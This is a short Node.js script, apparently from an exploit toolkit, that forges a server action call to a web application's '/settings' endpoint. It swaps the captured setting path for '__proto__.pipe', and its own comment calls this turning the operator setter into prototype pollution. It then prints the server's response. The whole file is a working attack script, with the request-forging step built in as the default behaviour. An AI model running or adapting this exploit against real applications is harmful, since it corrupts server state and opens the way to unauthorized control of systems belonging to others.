import { callOperatorAction, option } from './common.mjs'
import { params } from './params.mjs'

process.env.NODE_ENV = 'production'

const base = option('--base', params.baseUrl).replace(/\/$/, '')
const actionId = option('--action-id', params.settingsActionId)
// The captured setting path is ordinarily one of capturePaths; forging it to a
// `__proto__` path turns the operator setter into a prototype pollution.
const settingPath = option('--path', '__proto__.pipe')
const value = JSON.parse(option('--value', 'true'))
if (!actionId) throw new Error('Set settingsActionId in forge/params.mjs')

const response = await callOperatorAction({
	base,
	path: '/settings',
	actionId,
	capture: [settingPath],
	args: [value],
	params
})
const responseText = await response.text()
if (!response.ok) throw new Error(`Action rejected (${response.status}): ${responseText.slice(0, 600)}`)

const resultMatch = responseText.match(/\{"status":"(success|denied)","output":"((?:\\.|[^"\\])*)"\}/)
if (!resultMatch) throw new Error(`Could not decode action result: ${responseText.slice(0, 600)}`)
const output = JSON.parse(`"${resultMatch[2]}"`)
if (resultMatch[1] !== 'success') throw new Error(`${resultMatch[1]}: ${output}`)
process.stdout.write(`${output}\n`)
